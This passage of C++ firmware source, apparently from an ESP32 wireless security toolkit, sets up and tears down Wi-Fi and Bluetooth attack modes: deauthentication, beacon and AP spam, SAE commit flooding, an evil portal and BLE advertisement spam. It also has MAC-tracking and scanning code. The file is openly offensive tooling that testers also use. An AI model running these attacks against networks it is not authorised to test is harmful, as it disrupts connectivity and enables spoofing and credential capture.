  this->currentScanMode = scan_mode;
}

void WiFiScan::setLEDMode(int mode) {
  if (mode == MODE_ATTACK) {
    #ifdef HAS_FLIPPER_LED
      flipper_led.attackLED();
    #elif defined(XIAO_ESP32_S3) || defined(XIAO_ESP32_C5)
      xiao_led.attackLED();
    #elif defined(MARAUDER_M5STICKC)
      stickc_led.attackLED();
    #elif defined(HAS_NEOPIXEL_LED) || defined(HAS_T_DONGLE_LED)
      led_obj.setMode(MODE_ATTACK);
    #endif
  } else if (mode == MODE_SNIFF) {
    #ifdef HAS_FLIPPER_LED
      flipper_led.sniffLED();
    #elif defined(XIAO_ESP32_S3) || defined(XIAO_ESP32_C5)
      xiao_led.sniffLED();
    #elif defined(MARAUDER_M5STICKC)
      stickc_led.sniffLED();
    #elif defined(HAS_NEOPIXEL_LED) || defined(HAS_T_DONGLE_LED)
      led_obj.setMode(MODE_SNIFF);
    #endif
  } else if (mode == MODE_OFF) {
    #ifdef HAS_FLIPPER_LED
      flipper_led.offLED();
    #elif defined(XIAO_ESP32_S3) || defined(XIAO_ESP32_C5)
      xiao_led.offLED();
    #elif defined(MARAUDER_M5STICKC)
      stickc_led.offLED();
    #elif defined(HAS_NEOPIXEL_LED) || defined(HAS_T_DONGLE_LED)
      led_obj.setMode(MODE_OFF);
    #endif
  }
}

void WiFiScan::displayTargetFilter() {
  #ifdef HAS_SCREEN
    if (this->filterActive()) {
      display_obj.tft.setTextColor(TFT_RED, TFT_BLACK);
      display_obj.tft.setTextSize(1);
      display_obj.showCenterText("Transmitting...", (STATUS_BAR_WIDTH * 3) + 1, true);
      display_obj.tft.setTextColor(TFT_GREEN, TFT_BLACK);
      #ifdef HAS_MINI_SCREEN
        display_obj.tft.setTextSize(1);
      #else
        display_obj.tft.setTextSize(2);
      #endif

      display_obj.showCenterText("Targeted Networks", (STATUS_BAR_WIDTH * 3) + (CHAR_WIDTH) + 1);
      display_obj.tft.setTextSize(1);
      display_obj.tft.println();
      display_obj.tft.setTextColor(TFT_WHITE, TFT_BLACK);
      for (int i = 0; i < access_points->size(); i++) {
        AccessPoint access_point = access_points->get(i);
        if (access_point.selected) {
          String msg_str = "CH: " + (String)access_point.channel + " " +
                           screenName(access_point.essid);
          display_obj.showCenterText(msg_str.c_str(), display_obj.tft.getCursorY(), true);
        }
      }
    } else {
      display_obj.tft.setTextColor(TFT_RED, TFT_BLACK);
      #ifdef HAS_MINI_SCREEN
        display_obj.tft.setTextSize(1);
      #else
        display_obj.tft.setTextSize(2);
      #endif

      display_obj.showCenterText("No Networks Selected", (STATUS_BAR_WIDTH * 3) + (CHAR_WIDTH));
    }
  #endif
}

void WiFiScan::startWiFiAttacks(uint8_t scan_mode, uint16_t color, const char* title_string) {
  random_beacon_cycle_ready = false;
  rick_roll_identities_ready = false;
  funny_beacon_identities_ready = false;
  beacon_transmit_channel = 0;

  // Common wifi attack configurations
  #ifdef HAS_SCREEN
    this->setupScanDisplayArea(TFT_BLACK, color);
    #ifdef HAS_FULL_SCREEN
      display_obj.tft.fillRect(0,16,SCREEN_WIDTH,16, color);
      display_obj.tft.drawCentreString(String(title_string),SCREEN_WIDTH / 2,16,2);
    #endif
    #ifdef HAS_ILI9341
      display_obj.touchToExit();
    #endif
    display_obj.tft.setTextColor(TFT_GREEN, TFT_BLACK);
  #endif

  if ((scan_mode == WIFI_ATTACK_DEAUTH) ||
      (scan_mode == WIFI_ATTACK_DEAUTH_TARGETED) ||
      (scan_mode == WIFI_ATTACK_AUTH) ||
      (scan_mode == WIFI_ATTACK_BAD_MSG) ||
      (scan_mode == WIFI_ATTACK_BAD_MSG_TARGETED) ||
      (scan_mode == WIFI_ATTACK_SLEEP) ||
      (scan_mode == WIFI_ATTACK_SLEEP_TARGETED) ||
      (scan_mode == WIFI_ATTACK_AP_SPAM) ||
      (scan_mode == WIFI_ATTACK_CSA) ||
      (scan_mode == WIFI_ATTACK_QUIET)) {
    this->displayTargetFilter();
  }

  //wifi_ap_config_t ap_config;
  //ap_config.ssid_hidden = 1;

  ap_config.ap.ssid_hidden = 1;
  ap_config.ap.beacon_interval = 10000;
  ap_config.ap.ssid_len = 0;

  if (scan_mode == WIFI_ATTACK_SAE_COMMIT) {
    this->initMbedtls();
  }
        
  packets_sent = 0;
  esp_wifi_init(&cfg);
  #ifdef HAS_IDF_3
    esp_wifi_set_country(&country);
  #endif
  esp_wifi_set_storage(WIFI_STORAGE_RAM);
  if (scan_mode != WIFI_ATTACK_SAE_COMMIT) {
    esp_wifi_set_mode(WIFI_MODE_AP);
    esp_wifi_set_config(WIFI_IF_AP, &ap_config);
  }
  else {
    esp_wifi_set_mode(WIFI_MODE_STA);
  }
  esp_wifi_start();
  this->setMac();
  this->changeChannel(this->set_channel);
  esp_wifi_set_promiscuous(true);
  esp_wifi_set_max_tx_power(82);
  this->wifi_initialized = true;
  this->setLEDMode(MODE_ATTACK);
  initTime = millis();

  if (scan_mode == WIFI_ATTACK_RICK_ROLL) {
    generateNamedBeaconSet(
      rick_roll_identities,
      sizeof(rick_roll_identities) / sizeof(rick_roll_identities[0]),
      rick_roll
    );
    rick_roll_identities_ready = true;
  } else if (scan_mode == WIFI_ATTACK_FUNNY_BEACON) {
    generateNamedBeaconSet(
      funny_beacon_identities,
      sizeof(funny_beacon_identities) / sizeof(funny_beacon_identities[0]),
      funny_beacon
    );
    funny_beacon_identities_ready = true;
  }
}

bool WiFiScan::shutdownWiFi() {
  if (this->wifi_initialized) {
    if (!this->wifi_connected) {
      esp_wifi_set_promiscuous(false);
      WiFi.disconnect();
      WiFi.mode(WIFI_OFF);

      dst_mac = "ff:ff:ff:ff:ff:ff";
    
      esp_wifi_set_mode(WIFI_MODE_NULL);
      esp_wifi_stop();
      esp_wifi_restore();
      esp_wifi_deinit();
      esp_netif_deinit(); 
    }

    this->setLEDMode(MODE_OFF);

    this->_analyzer_value = 0;
  
    if (!this->wifi_connected)
      this->wifi_initialized = false;

    return true;
  }
  else {
    return false;
  }
}

bool WiFiScan::shutdownBLE() {
  #ifdef HAS_BT
    this->bt_cb_busy = false;
    this->bt_pending_clear = false;
    if (this->ble_initialized) {
      if (pAdvertising) pAdvertising->stop();
      if (pBLEScan) pBLEScan->stop();

      if (pBLEScan) pBLEScan->clearResults();

      delay(100);


      NimBLEDevice::deinit();

      this->_analyzer_value = 0;
      this->bt_frames = 0;
    
      this->ble_initialized = false;
    }
    else {
      return false;
    }

    this->setLEDMode(MODE_OFF);

  #endif

  return true;
}

// Function to stop all wifi scans
void WiFiScan::StopScan(uint8_t scan_mode) {
  #ifdef HAS_BT
    blerp_obj.Stop();
  #endif
  #ifdef HAS_SD
    if ((currentScanMode == REMOTE_ID_SCAN_ALL) ||
        (currentScanMode == REMOTE_ID_SCAN_TARGET))
      finishRemoteIdGpx();
  #endif
  if ((currentScanMode == WIFI_SCAN_PROBE) ||
  (currentScanMode == WIFI_SCAN_SAE_COMMIT) ||
  (currentScanMode == WIFI_SCAN_AP) ||
  (currentScanMode == WIFI_SCAN_WAR_DRIVE) ||
  (currentScanMode == WIFI_SCAN_EVIL_PORTAL) ||
  (currentScanMode == WIFI_SCAN_RAW_CAPTURE) ||
  (currentScanMode == WIFI_SCAN_STATION) ||
  (currentScanMode == WIFI_SCAN_SIG_STREN) ||
  (currentScanMode == WIFI_SCAN_AP_STA) ||
  (currentScanMode == WIFI_PING_SCAN) ||
  (currentScanMode == WIFI_ARP_SCAN) ||
  (currentScanMode == WIFI_PORT_SCAN_ALL) ||
  (currentScanMode == WIFI_SCAN_SSH) ||
  (currentScanMode == WIFI_SCAN_TELNET) ||
  (currentScanMode == WIFI_SCAN_SMTP) ||
  (currentScanMode == WIFI_SCAN_DNS) ||
  (currentScanMode == WIFI_SCAN_HTTP) ||
  (currentScanMode == WIFI_SCAN_HTTPS) ||
  (currentScanMode == WIFI_SCAN_RDP) ||
  (currentScanMode == WIFI_SCAN_PWN) ||
  (currentScanMode == WIFI_SCAN_PINESCAN) ||
  (currentScanMode == WIFI_SCAN_MULTISSID) ||
  (currentScanMode == WIFI_SCAN_EAPOL) ||
  (currentScanMode == WIFI_SCAN_ACTIVE_EAPOL) ||
  (currentScanMode == WIFI_SCAN_ACTIVE_LIST_EAPOL) ||
  (currentScanMode == WIFI_SCAN_ALL) ||
  (currentScanMode == WIFI_SCAN_DEAUTH) ||
  (currentScanMode == WIFI_ATTACK_BEACON_LIST) ||
  (currentScanMode == WIFI_ATTACK_BEACON_SPAM) ||
  (currentScanMode == WIFI_ATTACK_CSA) ||
  (currentScanMode == WIFI_ATTACK_QUIET) ||
  (currentScanMode == WIFI_ATTACK_AUTH) ||
  (currentScanMode == WIFI_ATTACK_DEAUTH) ||
  (currentScanMode == WIFI_ATTACK_DEAUTH_MANUAL) ||
  (currentScanMode == WIFI_ATTACK_DEAUTH_TARGETED) ||
  (currentScanMode == WIFI_ATTACK_BAD_MSG_TARGETED) ||
  (currentScanMode == WIFI_ATTACK_BAD_MSG) ||
  (currentScanMode == WIFI_ATTACK_SLEEP) ||
  (currentScanMode == WIFI_ATTACK_SLEEP_TARGETED) ||
  (currentScanMode == WIFI_ATTACK_SAE_COMMIT) ||
  (currentScanMode == WIFI_ATTACK_COOKIE_GUZZLER) ||
  (currentScanMode == WIFI_ATTACK_DOPPELGANGER) ||
  (currentScanMode == WIFI_ATTACK_MIMIC) ||
  (currentScanMode == WIFI_ATTACK_RICK_ROLL) ||
  (currentScanMode == WIFI_ATTACK_FUNNY_BEACON) ||
  (currentScanMode == WIFI_ATTACK_AP_SPAM) ||
  (currentScanMode == WIFI_PACKET_MONITOR) ||
  (currentScanMode == WIFI_SCAN_CHAN_ANALYZER) ||
  (currentScanMode == WIFI_SCAN_CHAN_ACT) ||
  (currentScanMode == WIFI_SCAN_PACKET_RATE) ||
  (currentScanMode == WIFI_CONNECTED) ||
  (currentScanMode == BT_SCAN_FLOCK) ||
  (currentScanMode == WIFI_SCAN_DETECT_FOLLOW) ||
  (currentScanMode == REMOTE_ID_SCAN_ALL) ||
  (currentScanMode == REMOTE_ID_SCAN_TARGET) ||
  (currentScanMode == LV_JOIN_WIFI) ||
  (this->wifi_initialized))
  {
    this->shutdownWiFi();

    if (!this->wifi_connected) {
      this->connected_network = "";
      this->ip_addr = IPAddress(0, 0, 0, 0);
      this->gateway = IPAddress(0, 0, 0, 0);
      this->subnet = IPAddress(0, 0, 0, 0);
    }

    if (currentScanMode == WIFI_SCAN_SIG_STREN) {
      for (int i = 0; i < access_points->size(); i++) {
        if (access_points->get(i).selected) {
          AccessPoint access_point = access_points->get(i);
          access_point.selected = false;
          access_points->set(i, access_point);
        }
      }
    }

    #ifdef HAS_SCREEN
      for (int i = 0; i < TFT_WIDTH; i++) {
        this->_analyzer_values[i] = 0;
      }
      this->analyzer_name_string = "";
      this->analyzer_name_update = true;
      this->mgmt_frames = 0;
      this->data_frames = 0;
      this->beacon_frames = 0;
      this->flock_devices = 0;
      this->req_frames = 0;
      this->resp_frames = 0;
      this->deauth_frames = 0;
      this->eapol_frames = 0;
      this->min_rssi = 0;
      this->max_rssi = -128;
      this->send_deauth = false;
      this->complete_eapol = 0;
      this->connected_devices = 0;

      WiFi.removeEvent(eventId);
    #endif

    // Portal teardown is required on headless targets too.
    evil_portal_obj.cleanup();
    evil_portal_obj.has_ap = false;
  }

  if ((currentScanMode == GPS_TRACKER) ||
          (currentScanMode == GPS_POI)) {
    this->writeFooter(currentScanMode == GPS_POI);
  }

  // Close POI file if wardrive was active
  if (currentScanMode == WIFI_SCAN_WAR_DRIVE)
    this->closePoiFile();


  if ((currentScanMode == BT_SCAN_ALL) ||
  (currentScanMode == BT_SCAN_IBEACON) ||
  (currentScanMode == BT_SCAN_FOX_HUNT) ||
  (currentScanMode == BT_SCAN_RAYBAN) ||
  (currentScanMode == BT_SCAN_AIRTAG) ||
  (currentScanMode == BT_SCAN_AIRTAG_MON) ||
  (currentScanMode == BT_SCAN_FLIPPER) ||
  (currentScanMode == BT_SCAN_FLOCK) ||
  (currentScanMode == BT_ATTACK_FINDMY_LIVE) ||
  (currentScanMode == BT_ATTACK_SOUR_APPLE) ||
  (currentScanMode == BT_ATTACK_APPLE_JUICE) ||
  (currentScanMode == BT_ATTACK_SWIFTPAIR_SPAM) ||
  (currentScanMode == BT_ATTACK_SPAM_ALL) ||
  (currentScanMode == BT_ATTACK_SAMSUNG_SPAM) ||
  (currentScanMode == BT_ATTACK_GOOGLE_SPAM) ||
  (currentScanMode == BT_ATTACK_FLIPPER_SPAM) ||
  (currentScanMode == BT_SPOOF_AIRTAG) ||
  (currentScanMode == BT_SCAN_SKIMMERS) ||
  (currentScanMode == BT_SCAN_ANALYZER) ||
  (currentScanMode == BT_SCAN_SIMPLE) ||
  (currentScanMode == WIFI_SCAN_WAR_DRIVE) ||
  (currentScanMode == BT_SCAN_SIMPLE_TWO) ||
  (currentScanMode == WIFI_SCAN_DETECT_FOLLOW) ||
  (currentScanMode == REMOTE_ID_SCAN_ALL) ||
  (currentScanMode == REMOTE_ID_SCAN_TARGET))
  {
    #ifdef HAS_BT
      #ifdef HAS_SCREEN
        for (int i = 0; i < TFT_WIDTH; i++) {
          this->_analyzer_values[i] = 0;
        }
        this->analyzer_name_string = "";
        this->analyzer_name_update = true;
      #endif

      for (int i = 0; i < ble_devices->size(); i++) {
        if (ble_devices->get(i).selected) {
          BleDevice ble_device = ble_devices->get(i);
          ble_device.selected = false;
          ble_devices->set(i, ble_device);
        }
      }

      this->shutdownBLE();
      this->ble_scanning = false;
    #endif
  }

  #ifdef HAS_SCREEN
    display_obj.display_buffer->clear();
    #ifdef SCREEN_BUFFER
      display_obj.screen_buffer->clear();
    #endif
    Serial.println(display_obj.display_buffer->size());
  
    display_obj.tteBar = false;
  #endif

  #ifdef HAS_GPS
    gps_obj.disable_queue();
  #endif
  guided_attack_profile = false;
}

void WiFiScan::getMAC(bool get_sta, uint8_t* mac) {
  char *buf;
  esp_wifi_init(&cfg2);
  #ifdef HAS_IDF_3
    esp_wifi_set_country(&country);
  #endif
  esp_wifi_set_storage(WIFI_STORAGE_RAM);
  esp_wifi_set_mode(WIFI_MODE_STA);
  esp_wifi_start();
  this->setMac();
  if (get_sta)
    esp_err_t mac_status = esp_wifi_get_mac(WIFI_IF_STA, mac);
  else
    esp_err_t mac_status = esp_wifi_get_mac(WIFI_IF_AP, mac);
  this->wifi_initialized = true;
  this->shutdownWiFi();
}

bool WiFiScan::mac_cmp(struct mac_addr addr1, struct mac_addr addr2) {
  //Return true if 2 mac_addr structs are equal.
  for (int y = 0; y < 6 ; y++) {
    if (addr1.bytes[y] != addr2.bytes[y]) {
      return false;
    }
  }
  return true;
}

bool WiFiScan::mac_cmp(uint8_t addr1[6], uint8_t addr2[6]) {
  //Return true if 2 mac_addr structs are equal.
  for (int y = 0; y < 6 ; y++) {
    if (addr1[y] != addr2[y]) {
      return false;
    }
  }
  return true;
}

#ifdef HAS_BT
  void WiFiScan::copyNimbleMac(const BLEAddress &addr, unsigned char out[6]) {
      #ifndef HAS_NIMBLE_2
        const uint8_t* bytes = addr.getNative();  // NimBLE gives MAC as uint8_t[6]
      #else
        const ble_addr_t* base_addr = addr.getBase();
        const uint8_t* bytes = base_addr->val;
      #endif
      for (int i = 0; i < 6; i++) {
          out[i] = bytes[i];
      }
  }
#endif

bool WiFiScan::seen_mac(unsigned char* mac, bool simple) {
  //Return true if this MAC address is in the recently seen array.

  struct mac_addr tmp;
  for (int x = 0; x < 6 ; x++) {
    tmp.bytes[x] = mac[x];
  }


  for (int x = 0; x < mac_history_len; x++) {
    if (this->mac_cmp(tmp, mac_history[x])) {
      return true;
    }
  }
  return false;
}

inline uint32_t WiFiScan::hash_mac(const uint8_t mac[6]) {
  uint32_t hash = 2166136261u;  // FNV offset basis

  for (int i = 0; i < 6; i++) {
    hash ^= mac[i];
    hash *= 16777619u;          // FNV prime
  }

  return hash;
}

int WiFiScan::update_mac_entry(const uint8_t mac[6], int8_t rssi, bool bt) {
  const uint32_t now_ms = millis();
  const uint32_t start_idx = hash_mac(mac) & (mac_history_len_half - 1);

  int32_t first_tombstone = -1;

  for (uint32_t probe = 0; probe < mac_history_len_half; probe++) {
    const uint32_t idx = (start_idx + probe) & (mac_history_len_half - 1);

    switch (mac_entry_state[idx]) {

      case EMPTY_ENTRY:
        // Insert new entry (prefer earlier tombstone if found)
        if (first_tombstone >= 0) {
          insert_mac_entry(first_tombstone, mac, now_ms, rssi, bt);
        } else {
          insert_mac_entry(idx, mac, now_ms, rssi, bt);
        }
        return EMPTY_ENTRY;

      case TOMBSTONE_ENTRY:
        // Remember first tombstone for possible reuse
        if (first_tombstone < 0) {
          first_tombstone = idx;
        }
        break;

      case VALID_ENTRY:
        // Check for MAC match
        if (memcmp(mac_entries[idx].mac, mac, 6) == 0) {
          mac_entries[idx].last_seen_ms = now_ms;

          #ifdef HAS_GPS
            mac_entries[idx].last_lat_e6 = gps_obj.getLatInt();
            mac_entries[idx].last_lon_e6 = gps_obj.getLonInt();
          #endif

          if (mac_entries[idx].frame_count < UINT16_MAX) {
            mac_entries[idx].frame_count++;
          }

          mac_entries[idx].rssi = rssi;

          return idx + mac_history_len_half;
        }
        break;
    }
  }

  // Table full: evict something (simple policy: overwrite first tombstone or oldest)
  evict_and_insert(mac, now_ms, rssi, bt);

  return TOMBSTONE_ENTRY;
}

inline void WiFiScan::insert_mac_entry(uint32_t idx, const uint8_t mac[6], uint32_t now_ms, int8_t rssi, bool bt) {
  memcpy(mac_entries[idx].mac, mac, 6);
  mac_entries[idx].last_seen_ms = now_ms;
  mac_entries[idx].frame_count = 1;
  #ifdef HAS_GPS
    mac_entries[idx].first_lat_e6 = gps_obj.getLatInt();
    mac_entries[idx].first_lon_e6 = gps_obj.getLonInt();
    mac_entries[idx].last_lat_e6 = gps_obj.getLatInt();
    mac_entries[idx].last_lon_e6 = gps_obj.getLonInt();
  #else
    mac_entries[idx].first_lat_e6 = 0;
    mac_entries[idx].first_lon_e6 = 0;
    mac_entries[idx].last_lat_e6 = 0;
    mac_entries[idx].last_lon_e6 = 0;
  #endif
  mac_entries[idx].following = false;
  mac_entries[idx].dloc = 0;
  mac_entries[idx].rssi = rssi;
  mac_entries[idx].bt = bt;
  mac_entry_state[idx] = VALID_ENTRY;
}

void WiFiScan::evict_and_insert(const uint8_t mac[6], uint32_t now_ms, int8_t rssi, bool bt) {
  const uint32_t EVICT_AGE_MS = TRACK_EVICT_SEC * 1000UL;

  // 1) Prefer reusing a tombstone if any exist.
  for (uint32_t i = 0; i < mac_history_len_half; i++) {
    if (mac_entry_state[i] == TOMBSTONE_ENTRY) {
      insert_mac_entry(i, mac, now_ms, rssi, bt);
      return;
    }
  }

  // Candidate among "expired" (age > EVICT_AGE_MS): lowest frame_count, then oldest
  int32_t victim_expired = -1;
  uint16_t victim_expired_frames = 0xFFFF;
  uint32_t victim_expired_age = 0;

  // Fallback candidate among all VALID: lowest frame_count, then oldest
  int32_t victim_any = -1;
  uint16_t victim_any_frames = 0xFFFF;
  uint32_t victim_any_age = 0;

  for (uint32_t i = 0; i < mac_history_len_half; i++) {
    if (mac_entry_state[i] != VALID_ENTRY) continue;

    const uint32_t age = (uint32_t)(now_ms - mac_entries[i].last_seen_ms);
    const uint16_t frames = mac_entries[i].frame_count;

    // Fallback (any valid): lowest frames, then oldest
    if (victim_any < 0 ||
        frames < victim_any_frames ||
        (frames == victim_any_frames && age > victim_any_age)) {
      victim_any = (int32_t)i;
      victim_any_frames = frames;
      victim_any_age = age;
    }

    // Expired group: lowest frames, then oldest (only if age exceeds threshold)
    if (age > EVICT_AGE_MS) {
      if (victim_expired < 0 ||
          frames < victim_expired_frames ||
          (frames == victim_expired_frames && age > victim_expired_age)) {
        victim_expired = (int32_t)i;
        victim_expired_frames = frames;
        victim_expired_age = age;
      }
    }
  }

  // Choose victim: prefer expired-group, else fallback group
  const int32_t victim = (victim_expired >= 0) ? victim_expired : victim_any;

  if (victim >= 0) {
    // Save evicted MAC for logging
    uint8_t evicted_mac[6];
    memcpy(evicted_mac, mac_entries[victim].mac, 6);

    // Overwrite victim with new entry
    insert_mac_entry((uint32_t)victim, mac, now_ms, rssi, bt);

    //Serial.println(macToString(evicted_mac) + " expired");
    return;
  }

  // If table is somehow inconsistent, just insert at 0.
  insert_mac_entry(0, mac, now_ms, rssi, bt);
}

static inline uint32_t age_ms(uint32_t now_ms, uint32_t last_seen_ms) {
  return (uint32_t)(now_ms - last_seen_ms); // wrap-safe
}

static inline int32_t iabs32(int32_t v) {
  return (v < 0) ? -v : v;
}

// Uses e6 degrees. No meters conversion at runtime.
// Writes computed location delta (e6 degrees) into out_dloc if provided.
static inline bool is_following_candidate_light(
    const MacEntry& e,
    uint32_t now_ms,
    int32_t* out_dloc = nullptr
) {
  const bool has_first = !(e.first_lat_e6 == 0 && e.first_lon_e6 == 0);
  const bool has_last  = !(e.last_lat_e6  == 0 && e.last_lon_e6  == 0);
  if (!has_first || !has_last) {
    if (out_dloc) 
      *out_dloc = 0;

    return false;
  }

  // Optional freshness limit (avoid super old "following" marks)
  const uint32_t MAX_AGE_MS = 10UL * 60UL * 1000UL; // 10 minutes
  if (age_ms(now_ms, e.last_seen_ms) > MAX_AGE_MS) {
    if (out_dloc)
      *out_dloc = 0;

    return false;
  }

  // Movement threshold:
  // meters are e6 degrees = meters * 9
  const int32_t THRESH_E6 = (int32_t)(2000 * 9); // ~75 m to-do: needs tuning

  int32_t dlat = iabs32(e.last_lat_e6 - e.first_lat_e6);
  int32_t dlon = iabs32(e.last_lon_e6 - e.first_lon_e6);

  // Rough longitude scaling for mid-latitudes (~0.75)
  dlon = (dlon * 3) / 4;

  // Cheap distance proxy
  int32_t d = (dlat > dlon) ? dlat : dlon;

  if (out_dloc) *out_dloc = d;

  return d >= THRESH_E6;
}

// Returns how many entries were written to out_top10 (0..10)
uint8_t WiFiScan::build_top10_for_ui(MacEntry* out_top10, MacSortMode mode) {
  if (!out_top10) return 0;

  const uint32_t now_ms = millis();

  int32_t top_idx[10];
  uint8_t top_count = 0;

  for (int i = 0; i < 10; i++)
    top_idx[i] = -1;

  auto better = [&](uint32_t a_idx, uint32_t b_idx) -> bool {
    const MacEntry& A = mac_entries[a_idx];
    const MacEntry& B = mac_entries[b_idx];

    const bool A_follow = is_following_candidate_light(A, now_ms);
    const bool B_follow = is_following_candidate_light(B, now_ms);

    // Following entries always rank ahead of non-following
    if (A_follow != B_follow)
      return A_follow && !B_follow;

    // Original sort rules
    if (mode == MacSortMode::MOST_FRAMES) {
      if (A.frame_count != B.frame_count)
        return A.frame_count > B.frame_count;

      return age_ms(now_ms, A.last_seen_ms) < age_ms(now_ms, B.last_seen_ms);
    } else if (mode == MacSortMode::HIGH_RSSI) {
        return A.rssi > B.rssi;      
    } else {
      const uint32_t ageA = age_ms(now_ms, A.last_seen_ms);
      const uint32_t ageB = age_ms(now_ms, B.last_seen_ms);
      if (ageA != ageB)
        return ageA < ageB;

      return A.frame_count > B.frame_count;
    }
  };

  for (uint32_t i = 0; i < mac_history_len_half; i++) {
    if (mac_entry_state[i] != VALID_ENTRY)
      continue;

    if (top_count < 10) {
      int pos = (int)top_count;
      while (pos > 0 && top_idx[pos - 1] >= 0 && better(i, (uint32_t)top_idx[pos - 1])) {
        top_idx[pos] = top_idx[pos - 1];
        pos--;
      }
      top_idx[pos] = (int32_t)i;
      top_count++;
      continue;
    }

    const int32_t worst_idx = top_idx[9];
    if (worst_idx < 0)
      continue;

    if (better(i, (uint32_t)worst_idx)) {
      int pos = 9;
      while (pos > 0 && top_idx[pos - 1] >= 0 && better(i, (uint32_t)top_idx[pos - 1])) {
        top_idx[pos] = top_idx[pos - 1];
        pos--;
      }
      top_idx[pos] = (int32_t)i;
    }
  }

  for (uint8_t k = 0; k < top_count; k++) {
    const int32_t src = top_idx[k];
    if (src >= 0) {
      int32_t dloc = 0;
      out_top10[k] = mac_entries[(uint32_t)src];
      out_top10[k].following = is_following_candidate_light(out_top10[k], now_ms, &dloc);
      out_top10[k].dloc = dloc;
    }
  }

  for (uint8_t k = top_count; k < 10; k++) {
    memset(&out_top10[k], 0, sizeof(MacEntry));
  }

  return top_count;
}


void WiFiScan::save_mac(unsigned char* mac) {
  //Save a MAC address into the recently seen array.
  if (this->mac_history_cursor >= mac_history_len) {
    this->mac_history_cursor = 0;
  }
  struct mac_addr tmp;
  for (int x = 0; x < 6 ; x++) {
    tmp.bytes[x] = mac[x];
  }

  mac_history[this->mac_history_cursor] = tmp;
  this->mac_history_cursor++;
}

String WiFiScan::security_int_to_string(int security_type) {
  //Provide a security type int from WiFi.encryptionType(i) to convert it to a String which Wigle CSV expects.
  String authtype = "";

  switch (security_type) {
    case WIFI_AUTH_OPEN:
      authtype = "[OPEN]";
      break;
  
    case WIFI_AUTH_WEP:
      authtype = "[WEP]";
      break;
  
    case WIFI_AUTH_WPA_PSK:
      authtype = "[WPA_PSK]";
      break;
  
    case WIFI_AUTH_WPA2_PSK:
      authtype = "[WPA2_PSK]";
      break;
  
    case WIFI_AUTH_WPA_WPA2_PSK:
      authtype = "[WPA_WPA2_PSK]";
      break;
  
    case WIFI_AUTH_WPA2_ENTERPRISE:
      authtype = "[WPA2]";
      break;

    //Requires at least v2.0.0 of https://github.com/espressif/arduino-esp32/
    case WIFI_AUTH_WPA3_PSK:
      authtype = "[WPA3_PSK]";
      break;

    #ifdef HAS_IDF_3
    case WIFI_AUTH_WPA3_ENTERPRISE:
      authtype = "[WPA3]";
      break;
    #endif
    case WIFI_AUTH_WPA2_WPA3_PSK:
      authtype = "[WPA2_WPA3_PSK]";
      break;

    case WIFI_AUTH_WAPI_PSK:
      authtype = "[WAPI_PSK]";
      break;
        
    default:
      authtype = "[UNDEFINED]";
  }

  return authtype;
}

void WiFiScan::startPcap(const char* file_name) {
  buffer_obj.pcapOpen(
    file_name,
    #if defined(HAS_SD)
      sd_obj.supported ? &SD :
    #endif
    NULL,
    save_serial // Set with commandline options
  );
}

void WiFiScan::startLog(const char* file_name) {
  buffer_obj.logOpen(
    file_name,
    #if defined(HAS_SD)
      sd_obj.supported ? &SD :
    #endif
    NULL,
    save_serial // Set with commandline options
  );
}

void WiFiScan::startGPX(const char* file_name) {
  buffer_obj.gpxOpen(
    file_name,
    #if defined(HAS_SD)
      sd_obj.supported ? &SD :
    #endif
    NULL,
    save_serial // Set with commandline options
  );
}

/*void WiFiScan::parseBSSID(const char* bssidStr, uint8_t* bssid) {
  sscanf(bssidStr, "%02X:%02X:%02X:%02X:%02X:%02X",
         &bssid[0], &bssid[1], &bssid[2],
         &bssid[3], &bssid[4], &bssid[5]);
}*/

void WiFiScan::setupScanDisplayArea(uint16_t background, uint16_t color) {
  #ifdef HAS_SCREEN
    display_obj.TOP_FIXED_AREA_2 = 48;
    display_obj.tteBar = true;
    display_obj.print_delay_1 = 15;
    display_obj.print_delay_2 = 10;
    //display_obj.initScrollValues(true);
    display_obj.tft.setTextWrap(false);
    display_obj.tft.setTextColor(background, color);
  #endif
}

void WiFiScan::writeNetworkInfo() {
  buffer_obj.append("\nSSID: " + (String)this->connected_network);
  buffer_obj.append("\nIP address: ");
  buffer_obj.append(this->ip_addr.toString());
  buffer_obj.append("\nGateway: ");
  buffer_obj.append(this->gateway.toString());
  buffer_obj.append("\nNetmask: ");
  buffer_obj.append(this->subnet.toString());
  buffer_obj.append("\nMAC: ");
  buffer_obj.append((String)WiFi.macAddress());
  buffer_obj.append("\n");
}

void WiFiScan::setWiFiMode(wifi_mode_t mode, wifi_promiscuous_cb_t cb) {
  esp_wifi_set_storage(WIFI_STORAGE_RAM);
  esp_wifi_set_mode(mode);
  esp_wifi_start();
  this->setMac();
  esp_wifi_set_promiscuous(true);
  esp_wifi_set_promiscuous_filter(&filt);
  esp_wifi_set_promiscuous_rx_cb(cb);
}

void WiFiScan::prepareScanStage(uint16_t color_1, uint16_t color_2, bool show_touch_banner) {
  #ifdef HAS_SCREEN
    #ifdef HAS_ILI9341
      // Views with dedicated on-screen buttons (e.g. Cookie Guzzler) opt out
      // of the "Touch to exit" banner since touching does NOT exit there.
      if (show_touch_banner)
        display_obj.touchToExit();
    #endif
    display_obj.tft.setTextColor(color_1, color_2);
    //display_obj.setupScrollArea(display_obj.TOP_FIXED_AREA_2, BOT_FIXED_AREA);
  #endif
}

void WiFiScan::RunPingScan(uint8_t scan_mode, uint16_t color) {
  if (scan_mode == WIFI_PING_SCAN)
    startLog("pingscan");
  else if (scan_mode == WIFI_ARP_SCAN)
    startLog("arpscan");

  this->setLEDMode(MODE_SNIFF);
  /*#ifdef HAS_FLIPPER_LED
    flipper_led.sniffLED();
  #elif defined(XIAO_ESP32_S3)
    xiao_led.sniffLED();
  #elif defined(MARAUDER_M5STICKC)
    stickc_led.sniffLED();
  #else
    led_obj.setMode(MODE_SNIFF);
  #endif*/
  
  #ifdef HAS_SCREEN
    this->setupScanDisplayArea(TFT_BLACK, color);
    #ifdef HAS_FULL_SCREEN
      display_obj.tft.fillRect(0,16,SCREEN_WIDTH,16, color);
      if (scan_mode == WIFI_PING_SCAN)
        display_obj.tft.drawCentreString("Ping Scan",SCREEN_WIDTH / 2,16,2);
      else if (scan_mode == WIFI_ARP_SCAN)
        display_obj.tft.drawCentreString("ARP Scan",SCREEN_WIDTH / 2,16,2);
    #endif
    this->prepareScanStage(TFT_RED, TFT_BLACK);
  #endif
  this->current_scan_ip = getNetworkIP(this->ip_addr, this->subnet);
  this->last_scan_ip = IPAddress(0, 0, 0, 0);
  //Serial.print(F("Cleared IPs: "));
  this->clearList(CLEAR_IPS);
  if (scan_mode == WIFI_PING_SCAN)
    Serial.println(F("Starting Ping Scan with..."));
